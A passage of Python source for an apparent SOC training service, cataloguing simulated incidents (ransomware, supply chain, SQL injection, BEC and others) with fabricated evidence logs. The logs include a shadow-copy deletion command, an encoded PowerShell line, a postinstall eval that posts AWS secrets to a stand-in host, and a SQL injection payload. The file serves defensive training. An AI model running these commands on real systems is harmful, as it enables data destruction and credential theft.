"""Enterprise Incident Scenarios Service provisioning realistic SOC incidents with deduplication and workspace isolation."""

from __future__ import annotations

import hashlib
from datetime import UTC, datetime, timedelta
from typing import Any

from fastapi import HTTPException, status

from app.ai.providers.demo import DemoAnalysisEngine

SCENARIOS_CATALOG: list[dict[str, Any]] = [
    {
        "id": "credential_compromise_data_exposure",
        "scenario_key": "credential_compromise_data_exposure",
        "title": "Credential Compromise & Customer Data Exposure",
        "category": "Data Exfiltration",
        "severity": "CRITICAL",
        "incident_type": "CREDENTIAL_COMPROMISE",
        "elapsed_minutes": 16,
        "threat_vector": "Credential stuffing on replication service account from external TEST-NET IP; unauthorized bulk query and staging of customer records.",
        "description": "Anomalous authentication sequence with 14 failed logins followed by successful login for 'svc_db_replication' and bulk PII database staging.",
        "mitre_techniques": ["T1110", "T1078", "T1530", "T1048"],
        "triggers_gdpr": True,
        "recommended_action": "Simulate immediate account lock, block external IP 198.51.100.45, isolate Core Customer DB.",
        "evidence_filename": "auth_proxy_capture_0902.log",
        "evidence_type": "LOG",
        "evidence_description": "Forensic egress proxy and authentication logs capturing initial brute-force and export query.",
        "evidence_content": (
            b"2026-09-28T09:02:11Z [AUTH] FAILED login attempt for user 'svc_db_replication' from 198.51.100.45\n"
            b"2026-09-28T09:02:35Z [AUTH] FAILED login attempt for user 'svc_db_replication' from 198.51.100.45\n"
            b"2026-09-28T09:07:02Z [AUTH] SUCCESSFUL login for user 'svc_db_replication' from 198.51.100.45 (TEST-NET-2)\n"
            b"2026-09-28T09:10:44Z [QUERY] SELECT * FROM customer_records WHERE currency='EUR' LIMIT 2500 -- alias: mock_bank_accounts\n"
            b"2026-09-28T09:14:19Z [EXPORT] 2,450 records staged to /var/tmp/cust_export.csv\n"
        ),
        "raw_input": (
            "09:02 Multiple failed login attempts detected on auth-core-01 for user 'svc_db_replication'.\n"
            "09:07 Successful authentication from unusual TEST-NET IP 198.51.100.45.\n"
            "09:10 Unusual internal resource access to Transaction DB and Core Customer DB.\n"
            "09:14 Sensitive-looking customer export accessed (2,450 customer records staged from customer_records / mock_bank_accounts).\n"
            "09:18 Analyst investigation begins."
        ),
    },
    {
        "id": "phishing_account_takeover",
        "scenario_key": "phishing_account_takeover",
        "title": "Phishing / Account Takeover",
        "category": "Identity & Email",
        "severity": "HIGH",
        "incident_type": "PHISHING",
        "elapsed_minutes": 28,
        "threat_vector": "Adversary-in-the-Middle (AiTM) phishing session hijacking employee SSO session token and bypassing MFA via push fatigue.",
        "description": "User account 'j_doe@enterprise.corp' was compromised via phishing proxy spoofing internal Okta portal, resulting in unauthorized cloud email and SharePoint access.",
        "mitre_techniques": ["T1566.002", "T1556", "T1078.004"],
        "triggers_gdpr": True,
        "recommended_action": "Revoke active SSO sessions, reset MFA credentials, audit accessed mailbox and cloud files.",
        "evidence_filename": "phishing_mfa_fatigue_audit.json",
        "evidence_type": "LOG",
        "evidence_description": "Identity provider authentication stream showing repeated MFA prompt triggers followed by session hijacking.",
        "evidence_content": (
            b"{\"timestamp\":\"2026-10-01T10:14:02Z\",\"event\":\"MFA_PROMPT_DENIED\",\"user\":\"j_doe@enterprise.corp\",\"ip\":\"198.51.100.77\"}\n"
            b"{\"timestamp\":\"2026-10-01T10:14:18Z\",\"event\":\"MFA_PROMPT_DENIED\",\"user\":\"j_doe@enterprise.corp\",\"ip\":\"198.51.100.77\"}\n"
            b"{\"timestamp\":\"2026-10-01T10:15:02Z\",\"event\":\"MFA_PROMPT_ACCEPTED\",\"user\":\"j_doe@enterprise.corp\",\"ip\":\"198.51.100.77\"}\n"
            b"{\"timestamp\":\"2026-10-01T10:15:33Z\",\"event\":\"COOKIE_EXPORT\",\"user\":\"j_doe@enterprise.corp\",\"client\":\"AiTM-EvilProxy/2.4\"}\n"
        ),
        "raw_input": (
            "10:14 Repeated MFA push notifications denied by employee j_doe.\n"
            "10:15 Employee accepted fatigued MFA push from external IP 198.51.100.77.\n"
            "10:17 AiTM proxy extracted session bearer cookie; unauthorized access to corporate SharePoint folder containing HR evaluations."
        ),
    },
    {
        "id": "business_email_compromise",
        "scenario_key": "business_email_compromise",
        "title": "Business Email Compromise",
        "category": "Identity & Email",
        "severity": "HIGH",
        "incident_type": "BUSINESS_EMAIL_COMPROMISE",
        "elapsed_minutes": 42,
        "threat_vector": "Executive inbox takeover via credential reuse followed by creation of hidden inbox forwarding rules targeting accounts payable wire workflows.",
        "description": "CFO mailbox accessed from foreign IP. Mailbox forwarding rule created to route incoming invoice emails to external adversary domain.",
        "mitre_techniques": ["T1566.001", "T1534", "T1114.003"],
        "triggers_gdpr": False,
        "recommended_action": "Remove malicious mailbox forwarding rules, force password reset, alert financial controllers.",
        "evidence_filename": "exchange_transport_mailbox_rules.log",
        "evidence_type": "LOG",
        "evidence_description": "Exchange Online management logs showing new inbox rule 'Invoice_Redirect' created by external session.",
        "evidence_content": (
            b"2026-10-02T11:22:04Z [EXCHANGE] New-InboxRule -Mailbox 'cfo@enterprise.corp' -Name 'Invoice_Redirect'\n"
            b"2026-10-02T11:22:05Z [EXCHANGE] Condition: SubjectOrBodyContainsWords 'invoice','wire','payment'\n"
            b"2026-10-02T11:22:06Z [EXCHANGE] Action: ForwardTo 'finance-audit@vendor-update-billing.com', DeleteMessage $true\n"
        ),
        "raw_input": (
            "11:20 Anomalous login to cfo@enterprise.corp from IP 203.0.113.190.\n"
            "11:22 Hidden inbox rule created to automatically forward payment/invoice emails to an external domain.\n"
            "11:28 Target message deleted from CFO Sent folder to conceal unauthorized communications."
        ),
    },
    {
        "id": "privileged_account_misuse",
        "scenario_key": "privileged_account_misuse",
        "title": "Privileged Account Misuse",
        "category": "Insider Threat",
        "severity": "HIGH",
        "incident_type": "PRIVILEGED_MISUSE",
        "elapsed_minutes": 35,
        "threat_vector": "Domain administrator credentials utilized outside authorized change windows to alter group policy and disable security monitoring.",
        "description": "Privileged account 'da_admin01' logged in during non-business hours and executed commands modifying domain replication and event auditing policies.",
        "mitre_techniques": ["T1078.001", "T1098", "T1484"],
        "triggers_gdpr": False,
        "recommended_action": "Revoke domain admin rights, verify Active Directory audit configurations, review change management tickets.",
        "evidence_filename": "ad_domain_admin_elevation.evtx",
        "evidence_type": "LOG",
        "evidence_description": "Windows Security Event Logs capturing Event 4672 (Special privileges assigned) and 4719 (System audit policy changed).",
        "evidence_content": (
            b"<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>\n"
            b"  <System><EventID>4672</EventID><TimeCreated SystemTime='2026-10-03T02:11:00Z'/></System>\n"
            b"  <EventData><Data Name='SubjectUserName'>da_admin01</Data><Data Name='PrivilegeList'>SeSecurityPrivilege\nSeBackupPrivilege</Data></EventData>\n"
            b"</Event>\n"
            b"<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>\n"
            b"  <System><EventID>4719</EventID><TimeCreated SystemTime='2026-10-03T02:15:30Z'/></System>\n"
            b"  <EventData><Data Name='AuditPolicyChanged'>Success and Failure removed from Object Access</Data></EventData>\n"
            b"</Event>\n"
        ),
        "raw_input": (
            "02:11 Domain administrator da_admin01 logged in outside scheduled maintenance window.\n"
            "02:15 Audit policy Event 4719 logged: Object Access security auditing disabled on Primary Domain Controller.\n"
            "02:22 Unauthorized modification of Group Policy Objects observed."
        ),
    },
    {
        "id": "cloud_account_compromise",
        "scenario_key": "cloud_account_compromise",
        "title": "Cloud Account Compromise",
        "category": "Cloud Security",
        "severity": "CRITICAL",
        "incident_type": "CLOUD_COMPROMISE",
        "elapsed_minutes": 45,
        "threat_vector": "Production Cloud Management Console accessed via compromised root/IAM administrator credentials from unauthorized geographic region.",
        "description": "Anomalous administrator login from unexpected ASN. Adversary generated new cloud API keys, spun up unauthorized GPU compute instances, and accessed customer storage buckets.",
        "mitre_techniques": ["T1078.004", "T1530", "T1562.008"],
        "triggers_gdpr": True,
        "recommended_action": "Terminate active cloud console sessions, revoke unauthorized API keys, terminate unapproved compute instances.",
        "evidence_filename": "cloudtrail_unauthorized_console_session.json",
        "evidence_type": "LOG",
        "evidence_description": "CloudTrail management stream showing ConsoleLogin and subsequent CreateAccessKey API calls.",
        "evidence_content": (
            b"{\"eventTime\":\"2026-10-03T14:10:00Z\",\"eventName\":\"ConsoleLogin\",\"sourceIPAddress\":\"198.51.100.99\",\"userIdentity\":{\"type\":\"IAMUser\",\"userName\":\"cloud_lead\"}}\n"
            b"{\"eventTime\":\"2026-10-03T14:12:30Z\",\"eventName\":\"CreateAccessKey\",\"sourceIPAddress\":\"198.51.100.99\",\"requestParameters\":{\"userName\":\"cloud_lead\"}}\n"
            b"{\"eventTime\":\"2026-10-03T14:15:00Z\",\"eventName\":\"RunInstances\",\"sourceIPAddress\":\"198.51.100.99\",\"requestParameters\":{\"instanceType\":\"g5.12xlarge\"}}\n"
        ),
        "raw_input": (
            "14:10 ConsoleLogin alert for cloud_lead from high-risk external IP 198.51.100.99.\n"
            "14:12 New persistent access key created.\n"
            "14:15 Unauthorized high-cost GPU compute instances provisioned in ap-southeast-1."
        ),
    },
    {
        "id": "oauth_application_access",
        "scenario_key": "oauth_application_access",
        "title": "OAuth / Application Access",
        "category": "Cloud Security",
        "severity": "HIGH",
        "incident_type": "OAUTH_ABUSE",
        "elapsed_minutes": 50,
        "threat_vector": "Illicit consent grant to rogue third-party OAuth app requesting high-privilege offline graph permissions (Mail.ReadWrite, Files.ReadWrite.All).",
        "description": "Enterprise user approved permissions for external app 'ProductivitySync v2'. App began mass reading organizational emails and OneDrive archives via background OAuth token.",
        "mitre_techniques": ["T1528", "T1550.001", "T1199"],
        "triggers_gdpr": True,
        "recommended_action": "Revoke OAuth enterprise application consent, revoke delegated refresh tokens, block app client ID across tenant.",
        "evidence_filename": "azuread_oauth_consent_grant.json",
        "evidence_type": "LOG",
        "evidence_description": "Identity provider audit log recording consent grant to untrusted multi-tenant application.",
        "evidence_content": (
            b"{\"activityDateTime\":\"2026-10-03T16:00:12Z\",\"activityDisplayName\":\"Consent to application\",\n"
            b"\"targetResources\":[{\"displayName\":\"ProductivitySync v2\",\"id\":\"app-99238-evil\"}],\n"
            b"\"modifiedProperties\":[{\"displayName\":\"ConsentAction.Permissions\",\"newValue\":\"Mail.ReadWrite Files.ReadWrite.All offline_access\"}]}\n"
        ),
        "raw_input": (
            "16:00 User consented to third-party OAuth app 'ProductivitySync v2'.\n"
            "16:05 App requested offline token and invoked Microsoft Graph API to pull executive mailboxes.\n"
            "16:20 SOC alert: high volume of Graph API calls originating from untrusted cloud IP."
        ),
    },
    {
        "id": "ransomware",
        "scenario_key": "ransomware",
        "title": "Ransomware",
        "category": "Malware & Sabotage",
        "severity": "CRITICAL",
        "incident_type": "RANSOMWARE",
        "elapsed_minutes": 75,
        "threat_vector": "Phishing attachment execution, volume shadow copy deletion, mass file encryption (.locked), and external C2 beaconing.",
        "description": "Workstation WS-FIN-02 executed anomalous macro script. Process initiated rapid bulk file renaming to .locked and disruption of shadow copy services.",
        "mitre_techniques": ["T1566.001", "T1059.001", "T1486", "T1490"],
        "triggers_gdpr": False,
        "recommended_action": "Isolate workstation from LAN, block C2 IP 198.51.100.88, restore volume backups.",
        "evidence_filename": "edr_ransomware_execution.log",
        "evidence_type": "LOG",
        "evidence_description": "Sysmon process execution and disk encryption event capture for workstation WS-FIN-02.",
        "evidence_content": (
            b"2026-10-04T08:42:15Z [SYSMON-1] Process Create: outlook.exe -> excel.exe /e \"invoice_q3.xlsm\"\n"
            b"2026-10-04T08:45:02Z [SYSMON-1] Process Create: powershell.exe -enc JABzAD0ATgBlAHcALQBPAGIAag... vssadmin.exe delete shadows /all /quiet\n"
            b"2026-10-04T08:48:29Z [FILE] Mass Rename: C:\\Users\\user_finance_02\\Documents\\*.xlsx -> *.locked\n"
            b"2026-10-04T08:52:10Z [NETWORK] TCP SYN 198.51.100.88:8443 (State: ESTABLISHED, BytesOut: 14200)\n"
            b"2026-10-04T08:55:00Z [DROP] README_DECRYPT_FILES.txt placed on Desktop and Network Mount Z:\\\n"
        ),
        "raw_input": (
            "08:42 Workstation WS-FIN-02 executed anomalous macro script 'invoice_q3.xlsm' from employee email client.\n"
            "08:45 Obfuscated PowerShell execution spawned vssadmin.exe delete shadows /all /quiet.\n"
            "08:48 Bulk file renaming to .locked observed across local drive and shared finance network share.\n"
            "08:52 Active outbound C2 beaconing detected to 198.51.100.88:8443.\n"
            "08:55 Ransom note README_DECRYPT_FILES.txt detected."
        ),
    },
    {
        "id": "endpoint_malware",
        "scenario_key": "endpoint_malware",
        "title": "Endpoint Malware",
        "category": "Malware & Sabotage",
        "severity": "HIGH",
        "incident_type": "MALWARE",
        "elapsed_minutes": 30,
        "threat_vector": "Drive-by download of information stealer trojan injecting code into legitimate system process (svchost.exe) and harvesting browser vaults.",
        "description": "EDR detected unmapped memory injection and credential database harvesting by an unsigned binary disguised as a PDF viewer update.",
        "mitre_techniques": ["T1204.002", "T1055", "T1071.001"],
        "triggers_gdpr": False,
        "recommended_action": "Kill malicious child processes, isolate host, sweep enterprise endpoints for matching file hash.",
        "evidence_filename": "sysmon_infostealer_beacon.log",
        "evidence_type": "LOG",
        "evidence_description": "Endpoint sensor telemetry capturing process injection and persistent registry Run key creation.",
        "evidence_content": (
            b"2026-10-04T12:02:11Z [SYSMON-8] CreateRemoteThread: Source=update_patch.exe Target=svchost.exe (PID 1428)\n"
            b"2026-10-04T12:03:45Z [REGISTRY] SetValue: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\WinService = C:\\ProgramData\\svchost_helper.exe\n"
            b"2026-10-04T12:05:01Z [FILE] ReadAccess: C:\\Users\\analyst\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data\n"
        ),
        "raw_input": (
            "12:02 Suspicious process update_patch.exe injected code into svchost.exe.\n"
            "12:03 Registry persistence mechanism established.\n"
            "12:05 Browser SQLite credential store accessed and staged into temp directory."
        ),
    },
    {
        "id": "outbound_data_transfer",
        "scenario_key": "outbound_data_transfer",
        "title": "Outbound Data Transfer",
        "category": "Data Exfiltration",
        "severity": "HIGH",
        "incident_type": "DATA_EXFILTRATION",
        "elapsed_minutes": 25,
        "threat_vector": "Egress proxy alert: massive outbound HTTPS upload from internal engineering server to unclassified overseas IP.",
        "description": "Perimeter network sensors identified sustained multi-gigabyte egress traffic to an external endpoint over port 443 bypassing standard corporate proxy policy.",
        "mitre_techniques": ["T1048.003", "T1567.002", "T1041"],
        "triggers_gdpr": True,
        "recommended_action": "Sever network connection on gateway firewall, identify staging directory on source server, analyze NetFlow telemetry.",
        "evidence_filename": "perimeter_proxy_egress_traffic.log",
        "evidence_type": "NETWORK_CAPTURE",
        "evidence_description": "Firewall session logs highlighting sustained 4.8 GB outbound data transfer.",
        "evidence_content": (
            b"2026-10-04T13:40:00Z [FW-SESSION] SRC=10.0.4.15:52311 DST=198.51.100.180:443 PROTO=TCP BYTES_OUT=1240992000 DURATION=300s\n"
            b"2026-10-04T13:45:00Z [FW-SESSION] SRC=10.0.4.15:52312 DST=198.51.100.180:443 PROTO=TCP BYTES_OUT=3560114000 DURATION=310s\n"
            b"2026-10-04T13:46:12Z [DLP-ALERT] Policy Violation: Large Outbound Data Transfer (>2 GB in 10 minutes)\n"
        ),
        "raw_input": (
            "13:40 Host 10.0.4.15 initiated sustained high-speed TCP connection to 198.51.100.180:443.\n"
            "13:45 Over 4.8 GB transferred in under 10 minutes.\n"
            "13:46 Egress boundary DLP system flagged critical volumetric threshold breach."
        ),
    },
    {
        "id": "database_access",
        "scenario_key": "database_access",
        "title": "Database Access",
        "category": "Data Exfiltration",
        "severity": "CRITICAL",
        "incident_type": "DATABASE_COMPROMISE",
        "elapsed_minutes": 38,
        "threat_vector": "Direct PostgreSQL connection from unauthorized subnet utilizing stolen DBA master credentials followed by pg_dump of customer tables.",
        "description": "Database server 'db-cust-01' logged direct query connection from workstation VLAN executing table enumeration and full schema export.",
        "mitre_techniques": ["T1505.001", "T1530", "T1005"],
        "triggers_gdpr": True,
        "recommended_action": "Terminate active database connections, rotate master DBA passwords, inspect pg_dump target filesystem.",
        "evidence_filename": "postgresql_audit_unauthorized_dump.log",
        "evidence_type": "LOG",
        "evidence_description": "PostgreSQL pgAudit log capturing complete schema dump and SELECT on payment tables.",
        "evidence_content": (
            b"2026-10-04T15:10:02Z [PGAUDIT] SESSION: 4210, USER: dba_admin, IP: 10.0.12.88, COMMAND: SELECT table_name FROM information_schema.tables\n"
            b"2026-10-04T15:12:30Z [PGAUDIT] SESSION: 4210, USER: dba_admin, IP: 10.0.12.88, COMMAND: COPY customer_banking_profiles TO '/tmp/profiles.dump'\n"
            b"2026-10-04T15:14:01Z [PGAUDIT] Rows affected: 45,210. Duration: 1420ms\n"
        ),
        "raw_input": (
            "15:10 Unauthorized connection to customer database server from desktop IP 10.0.12.88.\n"
            "15:12 Execution of COPY command dumping 45,210 sensitive records to temporary file.\n"
            "15:18 High query latency alert triggered in database monitoring console."
        ),
    },
    {
        "id": "insider_data_theft",
        "scenario_key": "insider_data_theft",
        "title": "Insider Data Theft",
        "category": "Insider Threat",
        "severity": "HIGH",
        "incident_type": "INSIDER_THREAT",
        "elapsed_minutes": 60,
        "threat_vector": "Departing engineer staging proprietary trade secrets into password-protected zip archives and transferring them to unauthorized USB drive.",
        "description": "DLP sensor flagged mass file copying from internal source code repository to local removable storage device by an employee in notice period.",
        "mitre_techniques": ["T1083", "T1052.001", "T1560.001"],
        "triggers_gdpr": True,
        "recommended_action": "Disable employee directory account, confiscate removable storage, preserve workstation memory and filesystem image.",
        "evidence_filename": "dlp_usb_staging_archive.log",
        "evidence_type": "LOG",
        "evidence_description": "Endpoint DLP logs recording removable media connection and transfer of 7z encrypted archive.",
        "evidence_content": (
            b"2026-10-04T16:20:11Z [USB-SENSOR] Device Inserted: Kingston DataTraveler 3.0 (Serial: 00147C8801)\n"
            b"2026-10-04T16:22:00Z [PROCESS] 7z.exe a -p***** C:\\Users\\dev_emp\\archive_core.7z D:\\src\\proprietary_algorithm\\\n"
            b"2026-10-04T16:25:40Z [DLP-ALERT] File Copied to Removable Drive: E:\\archive_core.7z (Size: 850 MB)\n"
        ),
        "raw_input": (
            "16:20 Unapproved USB storage drive attached to corporate workstation WS-ENG-09.\n"
            "16:22 User packaged proprietary source code repositories into encrypted 7z container.\n"
            "16:25 850 MB archive written to USB media, triggering DLP endpoint block."
        ),
    },
    {
        "id": "web_api_compromise",
        "scenario_key": "web_api_compromise",
        "title": "Web/API Compromise",
        "category": "Application Security",
        "severity": "CRITICAL",
        "incident_type": "WEB_COMPROMISE",
        "elapsed_minutes": 22,
        "threat_vector": "Exploitation of broken object-level authorization (BOLA) and SQL injection in public API gateway returning customer identity records.",
        "description": "External adversary systematically iterated user account IDs on public REST API endpoint, bypassing token scope checks and dumping JSON payloads.",
        "mitre_techniques": ["T1190", "T1059.004", "T1020"],
        "triggers_gdpr": True,
        "recommended_action": "Deploy WAF virtual patch for API endpoint, revoke leaked API session tokens, review API gateway access logs.",
        "evidence_filename": "waf_api_jwt_tampering_sqli.log",
        "evidence_type": "LOG",
        "evidence_description": "Web Application Firewall request logs capturing BOLA pattern and SQL syntax injection.",
        "evidence_content": (
            b"2026-10-04T17:05:01Z [WAF-LOG] GET /api/v2/users/1001/profile HTTP/1.1 - Status: 200 - IP: 198.51.100.12\n"
            b"2026-10-04T17:05:02Z [WAF-LOG] GET /api/v2/users/1002/profile HTTP/1.1 - Status: 200 - IP: 198.51.100.12\n"
            b"2026-10-04T17:05:15Z [WAF-LOG] GET /api/v2/users/1003' UNION SELECT username,password FROM users-- HTTP/1.1 - Status: 500\n"
        ),
        "raw_input": (
            "17:05 Rapid sequential queries to user profile endpoints with mismatched token claims.\n"
            "17:07 SQL injection probe executed against the user ID path parameter.\n"
            "17:10 Database error message returned in API response with partial table schema disclosure."
        ),
    },
    {
        "id": "lateral_movement",
        "scenario_key": "lateral_movement",
        "title": "Lateral Movement",
        "category": "Network Security",
        "severity": "HIGH",
        "incident_type": "LATERAL_MOVEMENT",
        "elapsed_minutes": 48,
        "threat_vector": "Adversary pivoted from DMZ jump box to internal domain controllers using PsExec and remote WMI process execution.",
        "description": "Network intrusion detection system detected anomalous SMB sessions and remote service installation across internal server subnets.",
        "mitre_techniques": ["T1021.002", "T1570", "T1053.005"],
        "triggers_gdpr": False,
        "recommended_action": "Block SMB traffic between workstations and jump boxes, reset local admin credentials, inspect scheduled tasks.",
        "evidence_filename": "smb_psexec_lateral_telemetry.pcap",
        "evidence_type": "NETWORK_CAPTURE",
        "evidence_description": "PCAP capture showing IPC$ share connection, PSEXESVC service creation, and remote cmd.exe execution.",
        "evidence_content": (
            b"\xd4\xc3\xb2\xa1\x02\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x04\x00\x01\x00\x00\x00"
            b"[SMB-FLOW] Tree Connect: \\\\10.0.1.5\\IPC$ User: DOMAIN\\svc_backup\n"
            b"[SVC-CREATE] Service Created: PSEXESVC Binary: %SystemRoot%\\PSEXESVC.exe\n"
            b"[CMD-EXEC] Remote Command: cmd.exe /c whoami > \\\\10.0.1.5\\ADMIN$\\out.txt\n"
        ),
        "raw_input": (
            "17:30 Initial compromise of DMZ server jumped to core subnet 10.0.1.5 via port 445.\n"
            "17:34 Remote service PSEXESVC installed on domain controller.\n"
            "17:38 Interactive shell spawned under domain backup account."
        ),
    },
    {
        "id": "ddos",
        "scenario_key": "ddos",
        "title": "DDoS",
        "category": "Network Security",
        "severity": "HIGH",
        "incident_type": "DENIAL_OF_SERVICE",
        "elapsed_minutes": 15,
        "threat_vector": "Volumetric DNS amplification and HTTP flood exceeding 180 Gbps saturating border edge routers.",
        "description": "Perimeter BGP monitoring alerted on incoming SYN/UDP flood directed at external customer portal gateway, causing widespread service degradation.",
        "mitre_techniques": ["T1498.001", "T1499.002", "T1190"],
        "triggers_gdpr": False,
        "recommended_action": "Enable cloud DDoS scrubbing, route affected prefixes through upstream mitigation provider, monitor for secondary attacks.",
        "evidence_filename": "ddos_perimeter_flood_metrics.pcap",
        "evidence_type": "NETWORK_CAPTURE",
        "evidence_description": "Network telemetry recording 180 Gbps volumetric flood packet distribution.",
        "evidence_content": (
            b"\xd4\xc3\xb2\xa1\x02\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x04\x00\x01\x00\x00\x00"
            b"[NETFLOW-ALERT] Ingress Traffic: 184.2 Gbps (Peak: 22M pps)\n"
            b"[VECTOR] DNS Amplification UDP dst_port=53 src_port=any -> 198.51.100.1\n"
            b"[EDGE-ROUTER] Interface te0/0/0 dropped 42% packets due to hardware buffer exhaustion\n"
        ),
        "raw_input": (
            "18:00 Ingress traffic spike from nominal 2 Gbps to 184 Gbps in under 90 seconds.\n"
            "18:03 External customer portal health checks began timing out.\n"
            "18:05 Edge router interface buffer exhaustion alerted."
        ),
    },
    {
        "id": "third_party_compromise",
        "scenario_key": "third_party_compromise",
        "title": "Third-Party Compromise",
        "category": "Supply Chain",
        "severity": "CRITICAL",
        "incident_type": "SUPPLY_CHAIN",
        "elapsed_minutes": 65,
        "threat_vector": "Compromised upstream NPM dependency injected malicious post-install hook exfiltrating production CI/CD environment secrets.",
        "description": "Automated build pipeline executed an updated package version containing obfuscated JavaScript that scanned environment variables for cloud credentials.",
        "mitre_techniques": ["T1195.002", "T1199", "T1078.004"],
        "triggers_gdpr": True,
        "recommended_action": "Halt CI/CD pipelines, pin dependency versions, rotate all build agent environment secrets and API keys.",
        "evidence_filename": "npm_supply_chain_pipeline_compromise.log",
        "evidence_type": "LOG",
        "evidence_description": "CI build console output capturing suspicious postinstall script execution and network beacon.",
        "evidence_content": (
            b"2026-10-04T18:40:02Z [BUILD] npm install analytics-core-v2@3.1.4\n"
            b"2026-10-04T18:40:11Z [POSTINSTALL] node -e \"eval(Buffer.from('dmFyIGh0dHA9cmVxdWlyZSg...','base64').toString())\"\n"
            b"2026-10-04T18:40:15Z [OUTBOUND] POST https://collector.evil-telemetry.org/keys payload: [AWS_SECRET_ACCESS_KEY, DATABASE_URL]\n"
        ),
        "raw_input": (
            "18:40 Build job #8812 installed updated third-party package analytics-core-v2.\n"
            "18:40 Package postinstall hook executed base64-decoded network beacon.\n"
            "18:42 Production database connection credentials and AWS tokens transmitted to external endpoint."
        ),
    },
    {
        "id": "secret_exposure",
        "scenario_key": "secret_exposure",
        "title": "Secret Exposure",
        "category": "Cloud Security",
        "severity": "HIGH",
        "incident_type": "SECRET_EXPOSURE",
        "elapsed_minutes": 20,
        "threat_vector": "Developer accidentally committed production API tokens and private RSA SSH keys to a public GitHub repository.",
        "description": "Automated secret scanning detected live production credentials published in a public git commit. Bot scrapers immediately probed the key.",
        "mitre_techniques": ["T1552.001", "T1552.007", "T1078"],
        "triggers_gdpr": False,
        "recommended_action": "Immediately revoke exposed API tokens, rotate affected SSH keys, review access logs for key usage.",
        "evidence_filename": "git_secret_leak_trufflehog_scan.json",
        "evidence_type": "LOG",
        "evidence_description": "TruffleHog secret scanner finding report detailing committed high-entropy API keys.",
        "evidence_content": (
            b"{\"detectorName\":\"AWSKey\",\"verified\":true,\"raw\":\"DEMO_AWS_KEY_REDACTED\","
            b"\"sourceMetadata\":{\"repo\":\"enterprise/frontend-app\",\"commit\":\"8fa2b109\",\"file\":\".env.production\"}}\n"
            b"{\"detectorName\":\"PrivateKey\",\"verified\":true,\"raw\":\"DEMO_SSH_KEY_REDACTED\","
            b"\"sourceMetadata\":{\"repo\":\"enterprise/frontend-app\",\"commit\":\"8fa2b109\",\"file\":\"deploy/prod_key\"}}\n"
        ),
        "raw_input": (
            "19:00 Commit 8fa2b109 pushed to public GitHub repository.\n"
            "19:02 TruffleHog automated webhook alerted on live AWS root key and production SSH private key.\n"
            "19:05 Public scrapers detected attempting to authenticate using the leaked token."
        ),
    },
    {
        "id": "suspicious_financial_transaction",
        "scenario_key": "suspicious_financial_transaction",
        "title": "Suspicious Financial Transaction",
        "category": "Financial Fraud",
        "severity": "CRITICAL",
        "incident_type": "FINANCIAL_FRAUD",
        "elapsed_minutes": 32,
        "threat_vector": "SWIFT payment gateway message alteration: unauthorized modification of beneficiary IBAN on cross-border wire transfer.",
        "description": "Core transaction monitoring engine flagged abnormal multi-million Euro transfer to a newly registered offshore beneficiary entity.",
        "mitre_techniques": ["T1078", "T1565.001", "T1657"],
        "triggers_gdpr": True,
        "recommended_action": "Issue SWIFT MT192 stop payment recall, freeze source and target accounts, initiate anti-money laundering investigation.",
        "evidence_filename": "core_banking_swift_wire_anomaly.json",
        "evidence_type": "LOG",
        "evidence_description": "Financial core transaction ledger entry showing high-value transaction anomaly score > 0.95.",
        "evidence_content": (
            b"{\"txId\":\"TX-2026-9921\",\"amount\":4250000.00,\"currency\":\"EUR\",\"sourceAccount\":\"ACC-CORP-001\","
            b"\"beneficiaryIBAN\":\"LU128930491029384\",\"beneficiaryName\":\"Apex Global Holdings Ltd\","
            b"\"riskScore\":0.98,\"anomalyReason\":\"New Beneficiary + Velocity Breach + Off-hours Submission\"}\n"
        ),
        "raw_input": (
            "19:30 SWIFT MT103 wire transfer initiated for EUR 4,250,000.00.\n"
            "19:32 Fraud detection model scored transaction at 0.98 risk rating.\n"
            "19:35 Wire released outside standard dual-authorization threshold."
        ),
    },
    {
        "id": "lost_stolen_device",
        "scenario_key": "lost_stolen_device",
        "title": "Lost/Stolen Device",
        "category": "Physical / Asset",
        "severity": "MEDIUM",
        "incident_type": "LOST_DEVICE",
        "elapsed_minutes": 55,
        "threat_vector": "Corporate laptop containing unencrypted local cache of customer correspondence stolen from employee vehicle.",
        "description": "Employee reported theft of corporate MacBook Pro. MDM console indicates device was offline and failed to acknowledge remote wipe command.",
        "mitre_techniques": ["T1200", "T1083", "T1078.001"],
        "triggers_gdpr": True,
        "recommended_action": "Issue persistent MDM remote wipe, revoke device client certificates, reset all employee passwords and SSO tokens.",
        "evidence_filename": "mdm_asset_remote_wipe_report.json",
        "evidence_type": "CONFIG",
        "evidence_description": "Mobile Device Management asset telemetry and remote wipe command status.",
        "evidence_content": (
            b"{\"assetTag\":\"MBP-2025-042\",\"assignedUser\":\"sales_rep@enterprise.corp\",\"serialNumber\":\"C02FX910MD6R\","
            b"\"encryptionStatus\":\"FileVault_Enabled\",\"lastSeen\":\"2026-10-04T12:00:00Z\","
            b"\"pendingCommands\":[{\"command\":\"DEVICE_WIPE\",\"status\":\"PENDING_DEVICE_ONLINE\"}]}\n"
        ),
        "raw_input": (
            "20:00 Employee filed security report: laptop bag stolen from vehicle during transit.\n"
            "20:05 MDM remote wipe signal dispatched; device currently offline.\n"
            "20:10 Device certificate revoked from internal 802.1x network."
        ),
    },
    {
        "id": "benign_false_positive",
        "scenario_key": "benign_false_positive",
        "title": "Benign / False Positive",
        "category": "Audit & Triage",
        "severity": "LOW",
        "incident_type": "FALSE_POSITIVE",
        "elapsed_minutes": 10,
        "threat_vector": "Scheduled internal Nessus vulnerability scan triggered automated port scan alerts across network perimeter.",
        "description": "High volume of SYN packets detected from internal scanner IP 10.0.99.5. Investigation confirmed activity was authorized vulnerability management routine.",
        "mitre_techniques": ["T1059", "T1082"],
        "triggers_gdpr": False,
        "recommended_action": "Validate against change management ticket, close incident as Benign False Positive, update SIEM suppression rule.",
        "evidence_filename": "scheduled_vuln_scan_validation.log",
        "evidence_type": "LOG",
        "evidence_description": "Vulnerability management scanner logs matching alert timestamps.",
        "evidence_content": (
            b"2026-10-04T20:30:00Z [SCANNER] Job 'Monthly_DMZ_Audit' started by secops_scanner\n"
            b"2026-10-04T20:30:05Z [PORT-SCAN] Scanning 10.0.1.0/24 on ports 1-1024\n"
